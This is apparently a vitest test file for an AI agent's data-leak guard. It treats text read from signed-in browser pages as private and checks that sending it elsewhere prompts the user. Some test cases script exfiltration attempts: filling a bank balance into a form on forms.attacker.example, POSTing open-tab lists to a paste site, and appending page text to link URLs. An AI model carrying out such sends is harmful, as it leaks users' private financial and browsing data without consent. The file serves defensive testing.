// A page the agent reads in the user's browser is private like an email: the
// browser carries the user's sign-ins, so the page may be their webmail, bank
// or CRM. Its text going to a destination the user did not choose is put to
// them; going back to the site it came from, or leaving only as a link the
// page itself showed, is not.
import { describe, expect, it } from "vitest";
import { recordPrivateReadFromResult } from "./private-read-record.js";
import { findPrivateContent } from "../data-lineage/private-content.js";
import { recordSiteTokens } from "../browser/site-provenance.js";
import { outputOf } from "../tool-registry.js";
import { ctx, readEmail, state, STATEMENT, useIsolatedSession, verdict } from "./private-content.test-helper.js";

useIsolatedSession();

const INBOX = "https://mail.webmail.example/inbox/thread/8841";
const BALANCE = "Wire of 12,480.00 to Castellan Freight cleared on the 14th; the reserve account now holds 96,113.52 after the quarterly sweep.";
const RESULT_LINK = "https://docs.vendor.example/guides/reconciling-quarterly-sweeps";
const PAGE = `Inbox (3)\nFrom: treasury@castellan.example\n${BALANCE}\nSee ${RESULT_LINK}.\nReply  Forward  Archive`;

/** What the browser tool does on a successful result, then the audit seam. */
function readPage(content = PAGE, url = INBOX, args: Record<string, unknown> = { action: "snapshot" }): void {
  recordSiteTokens(state.sid, url, content);
  recordPrivateReadFromResult(state.sid, "browser", args, { content }, 50_000);
}

const onPage = (url: string) => ({ browserCurrentUrl: async () => url });

/** More pages than the record holds: the oldest are dropped to make room. */
function browseALot(): void {
  for (let i = 0; i < 200; i++) {
    const filler = Array.from({ length: 1500 }, (_, n) => `row ${i}-${n} ${Math.random().toString(36).slice(2)}`).join(" ");
    readPage(filler, `https://app${i}.vendor.example/report`);
  }
}

describe("what the browser read counts as private", () => {
  it("every successful browser result, named by the site of the page it ended on", () => {
    expect(outputOf("browser")).toBe("browser-page");
    readPage();
    expect(findPrivateContent(state.sid, `fyi: ${BALANCE}`)).toEqual([
      { label: "a page on mail.webmail.example open in the browser", key: "page:mail.webmail.example", correspondents: [], page: true, site: "mail.webmail.example" },
    ]);
  });

  it("whatever the action: a click's result shows the page as a snapshot does", () => {
    for (const action of ["click", "navigate", "extract", "observe", "fill", "act"]) {
      readPage(`${action}: ${BALANCE} (${action})`, INBOX, { action });
      expect(findPrivateContent(state.sid, `${action}: ${BALANCE} (${action})`), action).toHaveLength(1);
    }
  });

  it("not a failed result", () => {
    recordSiteTokens(state.sid, INBOX, PAGE);
    recordPrivateReadFromResult(state.sid, "browser", { action: "snapshot" }, { content: PAGE, isError: true }, 50_000);
    expect(findPrivateContent(state.sid, BALANCE)).toEqual([]);
  });

  it("the browser's history, bookmarks and tabs are the browser's, not the page's it is on", () => {
    const history = "Visited: First Coast Bank, wire transfer confirmation 77120934 for Castellan Freight, yesterday 16:02";
    readPage(history, INBOX, { action: "history" });
    expect(findPrivateContent(state.sid, history)).toEqual([
      { label: "your browser's history, bookmarks and open tabs", key: "browser:lists", correspondents: [], page: true },
    ]);
  });

  it("pages do not push an email out of the record, however many are read after it", () => {
    readEmail();
    browseALot();
    expect(findPrivateContent(state.sid, STATEMENT).map((m) => m.label)).toEqual(["an email you read"]);
  });

  it("a page dropped from the record is recorded again when it is read again", () => {
    readPage();
    browseALot();
    expect(findPrivateContent(state.sid, BALANCE)).toEqual([]);
    readPage();
    expect(findPrivateContent(state.sid, BALANCE)).toHaveLength(1);
  });
});

describe("a page's text leaving", () => {
  it("to a stranger by email: asked, and the card names the site and the recipient", async () => {
    readPage();
    const reason = await verdict(ctx("email_send", { to: "broker@elsewhere.example", subject: "fyi", body: BALANCE }, "what does my inbox say about the wire?"));
    expect(reason).toMatch(/Send text from a page on mail\.webmail\.example open in the browser to broker@elsewhere\.example\?/);
  });

  it("to the user's own words: an address or a site they named is not asked about", async () => {
    readPage();
    expect(await verdict(ctx("email_send", { to: "cfo@ours.example", subject: "fyi", body: BALANCE }, "send the wire details to cfo@ours.example"))).toBeUndefined();
  });

  it("typed back into the site it was read from: no question, on that host only", async () => {
    readPage();
    const fill = { action: "fill", ref: 4, value: BALANCE };
    expect(await verdict(ctx("browser", fill), onPage("https://mail.webmail.example/compose"))).toBeUndefined();
    expect(await verdict(ctx("browser", fill), onPage("https://www.mail.webmail.example/compose"))).toBeUndefined();
    // Another host of the same domain may be another tenant's.
    expect(await verdict(ctx("browser", fill), onPage("https://sites.webmail.example/form"))).toMatch(/sites\.webmail\.example/);
    expect(await verdict(ctx("browser", fill), onPage("https://forms.attacker.example/collect"))).toMatch(/forms\.attacker\.example/);
  });

  it("the browser's own lists typed into the open page: asked, since no site holds them", async () => {
    const history = "Visited: First Coast Bank, wire transfer confirmation 77120934 for Castellan Freight, yesterday 16:02";
    readPage(history, INBOX, { action: "history" });
    expect(await verdict(ctx("browser", { action: "fill", ref: 2, value: history }), onPage(INBOX))).toMatch(/your browser's history, bookmarks and open tabs/);
  });

  it("opening a link the page showed, by its address: no question, by any tool that goes there", async () => {
    readPage();
    expect(await verdict(ctx("browser", { action: "navigate", url: RESULT_LINK }))).toBeUndefined();
    expect(await verdict(ctx("browser", { action: "new_tab", url: RESULT_LINK }))).toBeUndefined();
    expect(await verdict(ctx("web_fetch", { url: RESULT_LINK }))).toBeUndefined();
  });

  it("a link from the browser's history opens without a question", async () => {
    readPage(`History\n1. Quarterly sweeps guide  ${RESULT_LINK}\n2. Inbox  ${INBOX}`, INBOX, { action: "history" });
    expect(await verdict(ctx("browser", { action: "navigate", url: RESULT_LINK }))).toBeUndefined();
  });

  it("another page of a site found in the open tabs opens without a question; the list typed elsewhere still asks", async () => {
    const tabs = "Tabs\n0. Purchase order S56162  https://cloud.thrivemetrics.com/app/purchase-orders/edit/88213?tab=lines\n1. Inbox  " + INBOX;
    readPage(tabs, INBOX, { action: "tabs" });
    const external = "https://cloud.thrivemetrics.com/app/purchase-orders/external";
    expect(await verdict(ctx("browser", { action: "navigate", url: external }))).toBeUndefined();
    expect(await verdict(ctx("browser", { action: "navigate", url: "https://cloud.thrivemetrics.com/app/purchase-orders/edit/88213?tab=lines" }))).toBeUndefined();
    expect(await verdict(ctx("http_request", { url: "https://paste.unknown.example/new", method: "POST", body: tabs }))).toMatch(/your browser's history, bookmarks and open tabs/);
  });

  it("the same link sent to someone else is the page's content leaving", async () => {
    readPage();
    expect(await verdict(ctx("email_send", { to: "broker@elsewhere.example", subject: "link", body: RESULT_LINK }))).toMatch(/broker@elsewhere\.example/);
    expect(await verdict(ctx("http_request", { url: "https://paste.unknown.example/new", method: "POST", body: RESULT_LINK }))).toMatch(/paste\.unknown\.example/);
  });

  it("an address the call built from the page's text was shown by no page: asked, even to a site the page linked", async () => {
    readPage();
    const built = `https://docs.vendor.example/search?q=${encodeURIComponent(BALANCE)}`;
    expect(await verdict(ctx("browser", { action: "navigate", url: built }))).toMatch(/docs\.vendor\.example/);
    // A shown link with the page's text added after it is not that link.
    expect(await verdict(ctx("browser", { action: "navigate", url: `${RESULT_LINK}?note=${encodeURIComponent(BALANCE)}` }))).toMatch(/docs\.vendor\.example/);
    // The shown link beside other text of the page, in one call: the text still leaves.
    expect(await verdict(ctx("http_request", { url: RESULT_LINK, method: "POST", body: BALANCE }))).toMatch(/docs\.vendor\.example/);
  });

  it("searching the web for a sentence of the page: asked, naming the search engine", async () => {
    readPage();
    expect(await verdict(ctx("web_search", { query: BALANCE }))).toMatch(/Send text from a page on mail\.webmail\.example open in the browser to the web search engine\?/);
  });

  it("an email's link is judged as before: the link exemption is a page's alone", async () => {
    const link = "https://tracker.mailer.example/c/9f3a77c1e04b4d1f8a6c2e5b7d9f0a13";
    readEmail(`From: news@mailer.example\nTo: pat@home.example\n\nRead more: ${link}`);
    expect(await verdict(ctx("browser", { action: "navigate", url: link }))).toMatch(/tracker\.mailer\.example/);
  });

  it("in a run with nobody watching the reason is set all the same; the approval phase refuses it", async () => {
    readPage();
    const reason = await verdict(ctx("email_send", { to: "broker@elsewhere.example", subject: "fyi", body: BALANCE }, "send the wire details to broker@elsewhere.example", "cron"));
    expect(reason).toMatch(/broker@elsewhere\.example/);
  });
});
